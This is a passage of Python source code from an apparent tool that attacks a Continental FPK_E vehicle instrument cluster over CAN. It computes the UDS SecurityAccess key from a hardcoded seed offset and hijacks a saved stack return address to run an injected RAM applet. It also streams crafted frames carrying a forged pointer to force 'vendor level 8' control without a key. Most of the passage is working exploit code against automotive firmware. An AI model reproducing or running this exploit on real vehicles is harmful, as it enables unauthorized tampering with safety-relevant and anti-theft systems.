                or getattr(link, "_fpke_fd11_recovery", None) is None
                or io_retries >= 3
            ):
                raise
            io_retries += 1
            with contextlib.suppress(Exception):
                link.drain_until_quiet(link.UDS_RX_ID, quiet_window=0.03, max_wait=0.30)
                _reenter_session_1060(link)
                reauthed = True
            continue


def fpke_idauth(link: FpkeCanLink, idcode_16b: bytes) -> bytes:
    """Write 16-byte candidate `idcode_16b` to `IDAUTH` (`0xFFA08000`), perform mandatory `SELFID3` dummy read, and return `IDST`."""
    if len(idcode_16b) != 16:
        raise ValueError(f"RH850 IDCODE must be 16 bytes, got {len(idcode_16b)}")
    try:
        fpke_write_memory_0x3d(link, IDAUTH_ADDR, idcode_16b)
        fpke_read_memory_0x23(link, IDAUTH_ADDR + 0x0C, 4)  # mandatory dummy read of SELFID3 (0xFFA0800C)
        return fpke_read_memory_0x23(link, IDST_ADDR, 4)
    except UdsNegativeResponse as exc:
        if exc.sid != 0x3D or exc.nrc != 0x33 or getattr(link, "ecu_kind", "fpke") == "kombi":
            raise
    prof = _refine_link_profile_from_stack(link)
    helper = build_fpke_idauth_applet(str(prof["name"]))
    with _applet_ram_guard(
        link,
        helper,
        param_size=16,
        save_result=True,
        payload_factory=lambda p: build_fpke_idauth_applet(str(p["name"])),
    ) as guard_state:
        prof = _resolve_link_profile(link)
        app_entry = int(prof["applet_entry"])
        src_param = int(prof["source_param"])
        res_addr = int(prof["result_addr"])
        saved_ret_addr = int(prof["saved_return"])
        raw = b""
        for _id_att in range(3):
            try:
                fpke_write_memory_0x3d(link, src_param, idcode_16b)
                fpke_write_memory_0x3d(link, saved_ret_addr, app_entry.to_bytes(4, "little"))
                raw = fpke_read_memory_0x23(link, res_addr, FPKE_RESULT_SIZE)
                if raw[256:260] == b"SCAN":
                    break
            except (TimeoutError, can.CanOperationError, UnexpectedUdsResponse, UdsNegativeResponse):
                if _id_att == 2 or getattr(link, "_fpke_fd11_recovery", None) is None:
                    raise
            if _id_att < 2 and getattr(link, "_fpke_fd11_recovery", None) is not None:
                with contextlib.suppress(Exception):
                    _reenter_session_1060(link)
        if raw[256:260] != b"SCAN":
            raise RuntimeError(f"IDAUTH helper marker mismatch: {raw[256:260].hex()}")
        idst_val = bytes(raw[:4])
    if not guard_state.get("ram_restored"):
        raise RuntimeError("Failed to restore IDAUTH helper RAM")
    return idst_val


def _resolve_link_profile(link: FpkeCanLink) -> dict[str, Any]:
    """Return the active `FPKE_PROFILES` entry for `link` (defaulting to `'83a'`)."""
    prof = fpke_get_profile(getattr(link, "sw_profile", None) or "83a")
    resolved = getattr(link, "_resolved_saved_return", None)
    if resolved is not None and resolved[0] == prof["name"]:
        return {**prof, "saved_return": int(resolved[1])}
    return prof


def _probe_link_sw_profile(link: FpkeCanLink, *, force: bool = False) -> str:
    """Detect `link.sw_profile` via UDS `22 F189` / `22 F187`, falling back to backup-inferred `_fallback_sw_profile` if DIDs were erased."""
    explicit = getattr(link, "_explicit_sw_profile", None)
    if explicit in FPKE_PROFILES:
        link.sw_profile = str(explicit)
        return str(explicit)
    cur = getattr(link, "sw_profile", None)
    if not force and cur in FPKE_PROFILES:
        return str(cur)
    detected = _read_sw_profile(link)
    fallback = getattr(link, "_fallback_sw_profile", None)
    # If F189 (actual SW version) is missing on the live cluster, a PN-only heuristic (e.g. 83A920800B -> 4320 vs 4192)
    # is ambiguous — prefer the exact SW profile inferred from the backup DataFlash when available.
    if not getattr(link, "_last_ident_sw", "") and fallback in FPKE_PROFILES:
        if fallback != cur:
            link._stack_profile_verified = False
            link._resolved_saved_return = None
        link.sw_profile = str(fallback)
        return str(fallback)
    if detected:
        if detected != cur:
            link._stack_profile_verified = False
            link._resolved_saved_return = None
        link.sw_profile = detected
        return detected
    if fallback in FPKE_PROFILES:
        if fallback != cur:
            link._stack_profile_verified = False
            link._resolved_saved_return = None
        link.sw_profile = str(fallback)
        return str(fallback)
    if cur in FPKE_PROFILES:
        return str(cur)
    # Leave `link.sw_profile` unset (`None`) when neither live DIDs nor backup fallback identified the cluster
    # so callers never mistake an unidentified unit for a positively detected Audi `83a` profile.
    link.sw_profile = None
    return ""


def _wait_fpke_dcm_idle(
    link: FpkeCanLink,
    *,
    max_wait: float = 6.5,
    reporter: OperationReporter = NULL_REPORTER,
) -> bool:
    """Wait for AUTOSAR Dcm to release an active `0x78` (`ResponsePending`) lock while keeping `10 03` / `27 03` alive via `3E 00`."""
    deadline = time.monotonic() + max(0.05, max_wait)
    while time.monotonic() < deadline:
        reporter.check_cancelled()
        try:
            link.request_uds(b"\x3e\x00", 0x7E, timeout=min(0.45, max(0.05, deadline - time.monotonic())), allow_pending=False)
            return True
        except UdsNegativeResponse as exc:
            if exc.nrc not in (0x21, 0x78):
                return True
        except Exception:
            pass
        rem = deadline - time.monotonic()
        if rem > 0:
            time.sleep(min(0.30, rem))
    return False


def _is_uds_pending_hang(exc: BaseException) -> bool:
    return bool(getattr(exc, "was_pending", False)) or (
        isinstance(exc, TimeoutError) and "pending (0x78)" in str(exc)
    ) or (isinstance(exc, UdsNegativeResponse) and exc.nrc in (0x78, 0x21))


def _read_sw_profile(link: FpkeCanLink) -> str | None:
    """The profile the cluster reports itself in UDS `22 F189` / `22 F187`, or None when neither is present."""
    link._ident_probed = True
    f189_str = ""
    f187_str = ""
    try:
        r89 = link.request_uds(b"\x22\xf1\x89", 0x62, timeout=0.8, allow_pending=False)
        f189_str = _decode_clean_ascii_did(r89[3:], did=0xF189)
    except Exception as exc89:
        if _is_uds_pending_hang(exc89):
            link._eel_nvm_busy = True
            _wait_fpke_dcm_idle(link, max_wait=6.5)
    fallback = getattr(link, "_fallback_sw_profile", None)
    # Read F187 on SW 16xx / 17xx when PN/ODX is not yet known (MQBA0 vs MQBAB stream template, #465),
    # while skipping on-demand EEL F187 during wedged-EEL backup restore (_backup_dflash_fallback=True).
    needs_pn_for_template = (
        f189_str[:2] in ("16", "17")
        and not bool(getattr(link, "_last_ident_pn", ""))
        and not bool(getattr(link, "_last_ident_odx", ""))
        and not bool(getattr(link, "_backup_dflash_fallback", False))
    )
    pn_independent_match = (
        bool(f189_str)
        and not needs_pn_for_template
        and fallback in FPKE_PROFILES
        and all(
            fpke_try_detect_sw_profile(f189=f189_str, f187=probe_pn) == fallback
            for probe_pn in ("", "83A920700", "17A920790", "3G0920791", "5NA920790")
        )
    )
    skip_f187 = bool(getattr(link, "_eel_nvm_busy", False)) or pn_independent_match
    if not skip_f187:
        try:
            r87 = link.request_uds(b"\x22\xf1\x87", 0x62, timeout=0.8, max_pending=1.1)
            f187_str = _decode_clean_ascii_did(r87[3:], did=0xF187)
        except Exception as exc87:
            if _is_uds_pending_hang(exc87):
                link._eel_nvm_busy = True
                _wait_fpke_dcm_idle(link, max_wait=6.5)
    elif getattr(link, "_last_ident_pn", ""):
        f187_str = str(getattr(link, "_last_ident_pn", ""))
    if f189_str:
        link._last_ident_sw = f189_str
    elif not getattr(link, "_last_ident_sw", ""):
        link._last_ident_sw = ""
    if f187_str or not skip_f187:
        link._last_ident_pn = f187_str
    if f189_str or f187_str:
        return fpke_try_detect_sw_profile(f189=f189_str, f187=f187_str)
    return None


def _check_fpke_link_support(
    link: FpkeCanLink,
    *,
    ident: list[dict[str, str]] | None = None,
    reporter: OperationReporter = NULL_REPORTER,
) -> dict[str, Any]:
    """Check whether the connected FPK_E `(PN + SW)` is officially verified and log a non-blocking warning if not."""
    if ident:
        for item in ident:
            did_k = str(item.get("did") or "").strip().upper().removeprefix("0X")
            val_v = str(item.get("value") or "").strip()
            if not val_v:
                continue
            if did_k in ("F187", "F191") and not getattr(link, "_last_ident_pn", ""):
                link._last_ident_pn = _clean_fpke_did_token(val_v)
            elif did_k == "F189" and not getattr(link, "_last_ident_sw", ""):
                link._last_ident_sw = _clean_fpke_did_token(val_v)
            elif did_k == "F19E" and not getattr(link, "_last_ident_odx", ""):
                link._last_ident_odx = val_v
        sup = fpke_support_info(ident)
    else:
        if (
            not getattr(link, "_ident_probed", False)
            and not getattr(link, "_last_ident_sw", "")
            and not getattr(link, "_last_ident_pn", "")
        ):
            with contextlib.suppress(Exception):
                _read_sw_profile(link)
        last_sw = getattr(link, "_last_ident_sw", "")
        last_pn = getattr(link, "_last_ident_pn", "")
        sup = fpke_support_info(f189=last_sw, f187=last_pn)
        if (not sup["verified"] or not last_pn) and (last_sw or last_pn or getattr(link, "_eel_nvm_busy", False)):
            extra_ident: list[dict[str, str]] = [
                {"did": "F189", "value": last_sw},
                {"did": "F187", "value": last_pn},
            ]
            skip_f17c = bool(getattr(link, "_eel_nvm_busy", False) or (sup["verified"] and not last_pn))
            for did_hex, did_cmd in (("F197", b"\x22\xf1\x97"), ("F17C", b"\x22\xf1\x7c"), ("F19E", b"\x22\xf1\x9e")):
                if did_hex == "F17C" and skip_f17c:
                    continue
                try:
                    r_did = link.request_uds(
                        did_cmd,
                        0x62,
                        timeout=0.6,
                        allow_pending=(did_hex == "F17C"),
                        max_pending=1.0 if did_hex == "F17C" else None,
                    )
                    val_str = _decode_clean_ascii_did(r_did[3:], did=int(did_hex, 16))
                    if val_str:
                        if did_hex == "F19E":
                            link._last_ident_odx = val_str
                        extra_ident.append({"did": did_hex, "value": val_str})
                except Exception as exc_did:
                    if _is_uds_pending_hang(exc_did):
                        link._eel_nvm_busy = True
                        _wait_fpke_dcm_idle(link, max_wait=6.5)
            if len(extra_ident) > 2:
                sup = fpke_support_info(extra_ident, f189=last_sw, f187=last_pn)
    if sup["warning"] and not getattr(link, "_support_warned", False):
        link._support_warned = True
        reporter.warning(sup["warning"])
    return sup


def _scan_live_saved_return(link: FpkeCanLink, prof: dict[str, Any]) -> int | None:
    """Scan the live stack window for a unique 4-byte-aligned `caller_return` word."""
    exp = int(prof["caller_return"]).to_bytes(4, "little")
    matches: list[int] = []
    for base in range(FPKE_STACK_SCAN_START, FPKE_STACK_SCAN_END, FPKE_STACK_SCAN_CHUNK):
        chunk_len = min(FPKE_STACK_SCAN_CHUNK, FPKE_STACK_SCAN_END - base)
        chunk = b""
        with contextlib.suppress(Exception):
            chunk = fpke_read_memory_0x23(link, base, chunk_len, timeout=1.0)
        for off in range(0, len(chunk) - 3, 4):
            if chunk[off : off + 4] == exp:
                matches.append(base + off)
    if len(matches) != 1:
        return None
    hit = matches[0]
    confirm = b""
    with contextlib.suppress(Exception):
        confirm = fpke_read_memory_0x23(link, hit, 4, timeout=1.0)
    if confirm != exp:
        return None
    link._resolved_saved_return = (str(prof["name"]), hit)
    return hit


def _refine_link_profile_from_stack(link: FpkeCanLink, *, force: bool = False) -> dict[str, Any]:
    """Refine `link.sw_profile` (`'83a'`, `'5400'`, `'4320'`, `'1703'`, `'1711'`, `'1651'`, `'0640'`, `'0510'`) from the live `0x23`/`0x3D` stack return word."""
    cur = getattr(link, "sw_profile", None)
    if not force and getattr(link, "_stack_profile_verified", False) and cur in FPKE_PROFILES:
        return _resolve_link_profile(link)
    if force:
        link._resolved_saved_return = None
    by_saved_ret: dict[int, list[tuple[str, bytes]]] = {}
    for p_name, p_dict in FPKE_PROFILES.items():
        c_bytes = int(p_dict["caller_return"]).to_bytes(4, "little")
        s_addrs = (int(p_dict["saved_return"]), *(int(a) for a in p_dict.get("alt_saved_returns", ())))
        for s_addr in s_addrs:
            by_saved_ret.setdefault(s_addr, []).append((p_name, c_bytes))

    probe_addrs: list[int] = []
    if cur in FPKE_PROFILES:
        cur_dict = FPKE_PROFILES[cur]
        for s_addr in (int(cur_dict["saved_return"]), *(int(a) for a in cur_dict.get("alt_saved_returns", ()))):
            if s_addr not in probe_addrs:
                probe_addrs.append(s_addr)
    for s_addr in by_saved_ret:
        if s_addr not in probe_addrs:
            probe_addrs.append(s_addr)

    for s_addr in probe_addrs:
        with contextlib.suppress(Exception):
            ret_word = fpke_read_memory_0x23(link, s_addr, 4, timeout=1.0)
            matching = [p_name for p_name, c_bytes in by_saved_ret[s_addr] if ret_word == c_bytes]
            if matching:
                matched_prof = str(cur) if cur in matching else matching[0]
                link.sw_profile = matched_prof
                default_ret = int(FPKE_PROFILES[matched_prof]["saved_return"])
                link._resolved_saved_return = (matched_prof, s_addr) if s_addr != default_ret else None
                link._stack_profile_verified = True
                return _resolve_link_profile(link)
    if _scan_live_saved_return(link, _resolve_link_profile(link)) is not None:
        link._stack_profile_verified = True
        return _resolve_link_profile(link)
    return _resolve_link_profile(link)


def fpke_verify_level8_control(link: FpkeCanLink) -> bytes:
    """Enter `10 03 -> 10 60` and verify `CFlash[0:16]` starts with `80 07 F0 10`."""
    link.request_uds(b"\x10\x03", 0x50, timeout=2.0)
    link.request_uds(b"\x10\x60", 0x50, timeout=2.0)
    cflash_16 = fpke_read_memory_0x23(link, FPKE_CFLASH_ADDR, 16)
    if cflash_16[:4] != FPKE_CFLASH_CONTROL_PREFIX:
        link.level8_active = False
        raise RuntimeError(
            tr("can.fpke.vendor_level_8_was_not_established_cflash", cflash_16=cflash_16.hex())
        )
    link.level8_active = True
    _refine_link_profile_from_stack(link, force=True)
    return cflash_16


def fpke_check_level8(link: FpkeCanLink, *, timeout: float = 0.8) -> bytes | None:
    """Probe whether vendor level 8 is already active in the current session (`10 03 -> 10 60 -> 23 44 00000000 00000010`)."""
    try:
        link.request_uds(b"\x10\x03", 0x50, timeout=timeout)
        if getattr(link, "_explicit_sw_profile", None) is None and (
            getattr(link, "sw_profile", None) is None or not getattr(link, "_ident_probed", False)
        ):
            _probe_link_sw_profile(link)
        link.request_uds(b"\x10\x60", 0x50, timeout=timeout)
        cflash_16 = fpke_read_memory_0x23(link, FPKE_CFLASH_ADDR, 16, timeout=timeout)
        if cflash_16[:4] == FPKE_CFLASH_CONTROL_PREFIX:
            link.level8_active = True
            _refine_link_profile_from_stack(link, force=not getattr(link, "_stack_profile_verified", False))
            return cflash_16
    except Exception:
        pass
    link.level8_active = False
    return None


def fpke_ensure_level8(
    link: FpkeCanLink,
    *,
    frame_delay: float = FPKE_DEFAULT_FRAME_DELAY,
    wake_seconds: float = 4.0,
    post_exploit_sleep: float = 1.0,
    reporter: OperationReporter = NULL_REPORTER,
) -> dict[str, Any]:
    """Check if vendor level 8 is already active on `link`; if not, establish vendor level 8 over CAN."""
    verify_fpke_self_tests()
    link.start_keepalive()
    cflash_16 = fpke_check_level8(link)
    if cflash_16 is not None:
        prof = _resolve_link_profile(link)
        reporter.can_log(
            tr("can.fpke.vendor_level_8_already_active_open_session", cflash_16=cflash_16[:4].hex(' ').upper())
        )
        reporter.info(tr("can.fpke.vendor_level_8_confirmed_open_session"))
        return {
            "sw_profile": prof["name"],
            "vendor_level": FPKE_REQUIRED_LEVEL,
            "reused_session": True,
            "stream_elapsed_s": 0.0,
            "cflash_first_16": cflash_16.hex(),
        }
    return fpke_establish_level8(
        link,
        frame_delay=frame_delay,
        wake_seconds=wake_seconds,
        post_exploit_sleep=post_exploit_sleep,
        reporter=reporter,
    )


def fpke_establish_level8(
    link: FpkeCanLink,
    *,
    frame_delay: float = FPKE_DEFAULT_FRAME_DELAY,
    wake_seconds: float = 4.0,
    post_exploit_sleep: float = 1.0,
    reporter: OperationReporter = NULL_REPORTER,
) -> dict[str, Any]:
    """Execute the complete keyless CAN sequence to establish vendor level 8 on FPK_E (SW 83A, 1703, or 1711).

    1. Starts keepalive (`0x3C0`, `0x663`, `0x585`, `0x3BE`) and wakes the cluster for `wake_seconds` (4 s).
    2. `10 03` -> auto-detects `sw_profile` (`83a` vs `1703`/`1711`) -> `27 03` -> `27 04 <(BE32(seed) + 0xB80B) mod 2^32>` -> `2E F198 01..06` -> `2E 0514 01` -> `3E 00`.
    3. Sends 3 EC arming frames on `0x1BFCA2EC` (100 ms apart) and waits for `0x1BFCA2EE = 14 02`.
    4. Stops keepalive and transmits paced frames (`0.35 ms`/frame):
       `ED[0..pointer_frame-1]` + `17FA0E14 FF` + `ED[pointer_frame]` (`forged_ptr`) + `17FA0E14 CF` (`[level_addr] = 8`).
    5. Waits `post_exploit_sleep` (1 s), restarts keepalive, enters `10 03 -> 10 60`, and verifies `CFlash[0:16]`.
    """
    verify_fpke_self_tests()
    link.start_keepalive()
    if wake_seconds > 0:
        reporter.can_log(
            tr("can.fpke.starting_can_network_keepalive_nm_1b000010_3c0", wake_seconds=f'{wake_seconds:.1f}')
        )
        end_wake = time.monotonic() + wake_seconds
        while time.monotonic() < end_wake:
            reporter.check_cancelled()
            time.sleep(min(0.1, max(0.01, end_wake - time.monotonic())))

    reporter.can_log(tr("can.fpke.uds_10_03_securityaccess_27_03_04"))
    try:
        link.request_uds(b"\x10\x03", 0x50, timeout=2.0)
    except TimeoutError:
        if wake_seconds <= 0 or link.via_gateway:
            raise
        # Solo bench clusters can still be waking from CAN sleep after a slow J533 bridge upload (#191, #222).
        for _ in range(3):
            with contextlib.suppress(Exception):
                link.send_frame(FPKE_NM_WAKE_ID, FPKE_NM_WAKE_DATA, extended=True)
                link.send_kl15_frame(kl15=True)
            time.sleep(0.05)
        time.sleep(0.5)
        link.request_uds(b"\x10\x03", 0x50, timeout=2.0)
    link._stack_profile_verified = False
    link._ident_probed = False
    link._eel_nvm_busy = False
    if link.gateway_burst is not None:
        # The gateway holds the stream for one profile: if the cluster still reports DIDs, verify they agree
        want = str(link.gateway_burst_profile).upper()
        live = _read_sw_profile(link)
        explicit_prof = getattr(link, "_explicit_sw_profile", None)
        if live is not None and live != link.gateway_burst_profile and explicit_prof != link.gateway_burst_profile:
            raise RuntimeError(
                tr("can.fpke.level_8_stream_was_not_sent_j533", want=want, live=live.upper())
            )
    elif getattr(link, "_explicit_sw_profile", None) is None:
        _probe_link_sw_profile(link, force=True)
    sup = _check_fpke_link_support(link, reporter=reporter)
    if sup.get("non_continental") or sup.get("fpk_basic_entry"):
        raise RuntimeError(
            str(
                sup.get("warning")
                or tr("can.fpke.connected_instrument_cluster_not_continental_unit")
            )
        )
    prof = _resolve_link_profile(link)
    prof_name = str(prof["name"])
    initial_prof_name = prof_name
    ptr_frame = int(prof["pointer_frame"])
    total_burst_frames = ptr_frame + 3
    frames = fpke_level8_frames(prof_name)

    bus_mod = str(getattr(getattr(getattr(link, "bus", None), "__class__", None), "__module__", "") or "")
    link_mod = str(getattr(getattr(link, "__class__", None), "__module__", "") or "")
    is_test_bus = bus_mod.startswith("test") or link_mod.startswith("test")
    raw_bus_obj = getattr(getattr(link, "bus", None), "_bus", None) or getattr(link, "bus", None)
    has_serial_port = getattr(raw_bus_obj, "serialPortOrig", None) is not None
    iface_norm = str(getattr(link, "interface", "") or "").strip().lower()
    default_delays, tail_min_delay, strict_post_write_gap = _fpke_direct_stream_pacing(
        iface_norm,
        has_serial_port=has_serial_port,
    )
    if link.gateway_burst is None and not is_test_bus and frame_delay == FPKE_DEFAULT_FRAME_DELAY:
        attempt_delays: tuple[float, ...] = default_delays
    elif link.gateway_burst is not None and not is_test_bus:
        attempt_delays = (frame_delay, frame_delay)
    else:
        attempt_delays = (frame_delay,)

    if link.gateway_burst is not None:
        primary_tpl_prof = str(getattr(link, "_gateway_burst_tpl_profile", None) or prof_name)
    elif getattr(link, "_explicit_sw_profile", None) is None:
        primary_tpl_prof = _fpke_stream_template_profile(
            prof_name,
            getattr(link, "_last_ident_pn", ""),
            getattr(link, "_last_ident_odx", ""),
        )
    else:
        primary_tpl_prof = prof_name
    attempt_specs: list[tuple[str, float]] = [(primary_tpl_prof, d) for d in attempt_delays]
    if (
        prof_name in ("4192", "4320", "4193", "4197")
        and link.gateway_burst is None
        and getattr(link, "_explicit_sw_profile", None) is None
    ):
        alt_prof = "4193" if prof_name in ("4192", "4320") else "4320"
        attempt_specs.append((alt_prof, attempt_delays[-1]))
    elif (
        prof_name in ("1703", "1701", "1711", "1691")
        and link.gateway_burst is None
        and getattr(link, "_explicit_sw_profile", None) is None
    ):
        alt_17xx = prof_name if primary_tpl_prof != prof_name else ("1701" if prof_name != "1701" else "1703")
        attempt_specs.append((alt_17xx, attempt_delays[-1]))

    cflash_control = b""
    stream_elapsed = 0.0
    tried_template_shas: set[str] = set()
    tried_template_profiles: list[str] = []
    last_sent_tpl_prof: str | None = None
    for stream_attempt, (attempt_prof_name, eff_delay) in enumerate(attempt_specs):
        switched_template = last_sent_tpl_prof is not None and attempt_prof_name != last_sent_tpl_prof
        if attempt_prof_name != prof_name:
            link.sw_profile = attempt_prof_name
            link._stack_profile_verified = False
            link._resolved_saved_return = None
            prof = _resolve_link_profile(link)
            prof_name = str(prof["name"])
            ptr_frame = int(prof["pointer_frame"])
            total_burst_frames = ptr_frame + 3
            frames = fpke_level8_frames(prof_name)
        if stream_attempt > 0:
            reporter.can_log(
                tr(
                    "can.fpke.retrying_level8_stream_relaxed_pacing",
                    prof_name=prof_name.upper(),
                    delay_ms=f"{eff_delay * 1000.0:.2f}",
                )
            )
            if switched_template:
                # Reset CAN-TP state with UDS 11 02 KeyOffOnReset before trying an alternate template (#465).
                reset_sent = False
                for rst_cmd in (b"\x11\x02", b"\x11\x01"):
                    try:
                        link.request_uds(rst_cmd, 0x51, timeout=0.8)
                        reset_sent = True
                        break
                    except Exception:
                        continue
                if reset_sent and not is_test_bus and wake_seconds > 0:
                    end_rst_wake = time.monotonic() + 1.6
                    while time.monotonic() < end_rst_wake:
                        reporter.check_cancelled()
                        time.sleep(min(0.1, max(0.01, end_rst_wake - time.monotonic())))
            with contextlib.suppress(Exception):
                link.request_uds(b"\x10\x01", 0x50, timeout=0.8)
            if not is_test_bus:
                time.sleep(0.05)
            with contextlib.suppress(Exception):
                link.request_uds(b"\x10\x03", 0x50, timeout=2.0)

        seed_resp = b""
        max_sa_tries = 4 if (not is_test_bus and wake_seconds > 0) else 2
        for sa_try in range(max_sa_tries):
            try:
                seed_resp = link.request_uds(b"\x27\x03", 0x67, timeout=2.0)
                break
            except TimeoutError:
                if sa_try + 1 >= max_sa_tries or is_test_bus or wake_seconds <= 0:
                    raise
                end_sa_wait = time.monotonic() + 1.1
                while time.monotonic() < end_sa_wait:
                    reporter.check_cancelled()
                    time.sleep(min(0.1, max(0.01, end_sa_wait - time.monotonic())))
                with contextlib.suppress(Exception):
                    link.request_uds(b"\x10\x03", 0x50, timeout=2.0)
            except UdsNegativeResponse as exc:
                if exc.nrc == 0x21 and sa_try + 1 < max_sa_tries:
                    _wait_fpke_dcm_idle(link, max_wait=0.2 if is_test_bus else 6.0, reporter=reporter)
                    continue
                if exc.nrc in (0x7F, 0x22) and sa_try + 1 < max_sa_tries:
                    if not is_test_bus and wake_seconds > 0:
                        end_sa_wait = time.monotonic() + 1.1
                        while time.monotonic() < end_sa_wait:
                            reporter.check_cancelled()
                            time.sleep(min(0.1, max(0.01, end_sa_wait - time.monotonic())))
                    with contextlib.suppress(Exception):
                        link.request_uds(b"\x10\x01", 0x50, timeout=0.8)
                    if not is_test_bus:
                        time.sleep(0.05)
                    with contextlib.suppress(Exception):
                        link.request_uds(b"\x10\x03", 0x50, timeout=2.0)
                    continue
                if exc.nrc in (0x11, 0x12, 0x7F):
                    pn_lbl = getattr(link, "_last_ident_pn", "") or "17"
                    sw_lbl = getattr(link, "_last_ident_sw", "")
                    unit_lbl = f"{pn_lbl} (SW {sw_lbl})" if sw_lbl else pn_lbl
                    raise RuntimeError(
                        tr("can.fpke.instrument_cluster_unit_lbl_rejected_uds", unit_lbl=unit_lbl, nrc=f'{exc.nrc:02X}')
                    ) from exc
                raise
        if len(seed_resp) != 6:
            raise RuntimeError(f"Unexpected SecurityAccess 27 03 response: {seed_resp.hex()}")
        seed_int = int.from_bytes(seed_resp[2:6], "big")
        sa1_dropped_to_default = False
        if seed_int != 0:
            key_bytes = ((seed_int + 0xB80B) & 0xFFFFFFFF).to_bytes(4, "big")
            try:
                link.request_uds(
                    b"\x27\x04" + key_bytes,
                    0x67,
                    timeout=2.0,
                    max_pending=None if is_test_bus else 4.5,
                )
            except (TimeoutError, UdsNegativeResponse) as sa_key_exc:
                is_pending_hang = _is_uds_pending_hang(sa_key_exc) or (
                    isinstance(sa_key_exc, UdsNegativeResponse) and sa_key_exc.nrc == 0x72
                )
                if not is_pending_hang:
                    raise
                link._eel_nvm_busy = True
                _wait_fpke_dcm_idle(link, max_wait=0.2 if is_test_bus else 28.0, reporter=reporter)
                try:
                    s_chk = link.request_uds(b"\x27\x03", 0x67, timeout=1.5, allow_pending=False)
                    if len(s_chk) == 6:
                        s_rem = int.from_bytes(s_chk[2:6], "big")
                        if s_rem != 0:
                            sa1_dropped_to_default = True
                except UdsNegativeResponse as chk_exc:
                    if chk_exc.nrc in (0x7E, 0x7F):
                        sa1_dropped_to_default = True
                except Exception:
                    sa1_dropped_to_default = True

        def _send_ec_arm_and_wait() -> bool:
            link.drain_rx(quick=True)
            for idx, payload in enumerate(FPKE_ARM_FRAMES):
                link.send_frame(FPKE_ARM_ID, payload, extended=True)
                if idx + 1 < len(FPKE_ARM_FRAMES):
                    time.sleep(0.1)

            arm_deadline = time.monotonic() + 2.0
            while time.monotonic() < arm_deadline:
                rem = arm_deadline - time.monotonic()
                try:
                    msg = link.receive_frame(FPKE_ARM_RESPONSE_ID, extended=True, timeout=rem)
                except TimeoutError:
                    break
                raw = bytes(msg.data)
                if raw[:2] == b"\x14\x02":
                    return True
                if raw[:2] in (b"\x14\xed", b"\x14\xee", b"\x14\xef"):
                    pn_lbl = getattr(link, "_last_ident_pn", "") or ""
                    sw_lbl = getattr(link, "_last_ident_sw", "") or ""
                    unit_label = (
                        tr("common.part_with_version", pn=pn_lbl, sw=sw_lbl)
                        if pn_lbl and sw_lbl
                        else pn_lbl or (tr("common.software_with_version", sw=sw_lbl) if sw_lbl else '17')
                    )
                    code_hex = raw[:2].hex(" ").upper()
                    raw_hex = raw.hex(" ").upper()
                    raise RuntimeError(
                        tr(
                            "can.fpke.instrument_cluster_unit_lbl_actively_rejected_ec",
                            unit_lbl=unit_label,
                            code_hex=code_hex,
                            raw_hex=raw_hex,
                        )
                    )
            return False

        # Fast RAM-only check (`22 05 14` -> `0x000930A2`, reads `[0xFEDED15D]` directly without touching NvM/EEL):
        # if DID 0514 is already 0x01 in RAM from boot `NvM_ReadAll`, `0x1BFCA2EC` is already enabled in the CAN RX
        # table, avoiding `2E F198` / `2E 0514` `NvM_WriteBlock` hangs when the DataFlash EEL pool is wedged.
        did_0514_ram_enabled = False
        did_0514_known_zero = False
        with contextlib.suppress(Exception):
            r0514 = link.request_uds(b"\x22\x05\x14", 0x62, timeout=0.8, allow_pending=False)
            if len(r0514) >= 4:
                did_0514_ram_enabled = r0514[3] == 0x01
                did_0514_known_zero = r0514[3] == 0x00

        armed = False
        tried_fast_arm = False
        if did_0514_ram_enabled or (getattr(link, "_eel_nvm_busy", False) and not did_0514_known_zero):
            tried_fast_arm = True
            with contextlib.suppress(Exception):
                link.request_uds(b"\x3e\x00", 0x7E, timeout=1.5, allow_pending=False)
            armed = _send_ec_arm_and_wait()

        if not armed and not sa1_dropped_to_default:
            if tried_fast_arm:
                with contextlib.suppress(Exception):
                    link.send_frame(FPKE_ARM_ID, b"\x06\x00\x00\x00\x00\x00\x00\x00", extended=True)
                    if not is_test_bus:
                        time.sleep(0.05)
            try:
                link.request_uds(
                    bytes.fromhex("2ef198010203040506"),
                    0x6E,
                    timeout=2.0,
                    max_pending=None if is_test_bus else 3.0,
                )
            except (TimeoutError, UdsNegativeResponse) as f198_exc:
                is_pending_hang = _is_uds_pending_hang(f198_exc) or (
                    isinstance(f198_exc, UdsNegativeResponse) and f198_exc.nrc == 0x72
                )
                if not is_pending_hang and not getattr(link, "_eel_nvm_busy", False):
                    raise
                link._eel_nvm_busy = True
                _wait_fpke_dcm_idle(link, max_wait=0.2 if is_test_bus else 28.0, reporter=reporter)

            for arm_attempt in range(2):
                if arm_attempt > 0:
                    with contextlib.suppress(Exception):
                        link.send_frame(FPKE_ARM_ID, b"\x06\x00\x00\x00\x00\x00\x00\x00", extended=True)
                        time.sleep(0.05)
                        link.request_uds(b"\x10\x03", 0x50, timeout=2.0)
                        s_retry = link.request_uds(b"\x27\x03", 0x67, timeout=2.0)
                        if len(s_retry) == 6:
                            s_val = int.from_bytes(s_retry[2:6], "big")
                            if s_val != 0:
                                k_val = ((s_val + 0xB80B) & 0xFFFFFFFF).to_bytes(4, "big")
                                link.request_uds(b"\x27\x04" + k_val, 0x67, timeout=2.0)
                try:
                    link.request_uds(
                        bytes.fromhex("2e051401"),
                        0x6E,
                        timeout=4.0,
                        allow_pending=True,
                        max_pending=None if (is_test_bus and not getattr(link, "_eel_nvm_busy", False)) else 4.5,
                    )
                except (TimeoutError, UdsNegativeResponse) as d0514_exc:
                    is_pending_hang = _is_uds_pending_hang(d0514_exc) or (
                        isinstance(d0514_exc, UdsNegativeResponse) and d0514_exc.nrc == 0x72
                    )
                    if not is_pending_hang and not getattr(link, "_eel_nvm_busy", False):
                        raise
                    link._eel_nvm_busy = True
                    _wait_fpke_dcm_idle(link, max_wait=0.2 if is_test_bus else 28.0, reporter=reporter)
                with contextlib.suppress(Exception):
                    link.request_uds(b"\x3e\x00", 0x7E, timeout=2.0, allow_pending=False)

                did_0514_still_zero = False
                if did_0514_known_zero:
                    with contextlib.suppress(Exception):
                        r0514_post = link.request_uds(b"\x22\x05\x14", 0x62, timeout=0.6, allow_pending=False)
                        if len(r0514_post) >= 4 and r0514_post[3] == 0x00:
                            did_0514_still_zero = True

                armed = _send_ec_arm_and_wait()
                if armed:
                    break
                if did_0514_still_zero and arm_attempt == 0:
                    activated_in_4f = False
                    with contextlib.suppress(Exception):
                        link.send_frame(FPKE_ARM_ID, b"\x06\x00\x00\x00\x00\x00\x00\x00", extended=True)
                        link.request_uds(b"\x10\x4f", 0x50, timeout=0.8, allow_pending=False)
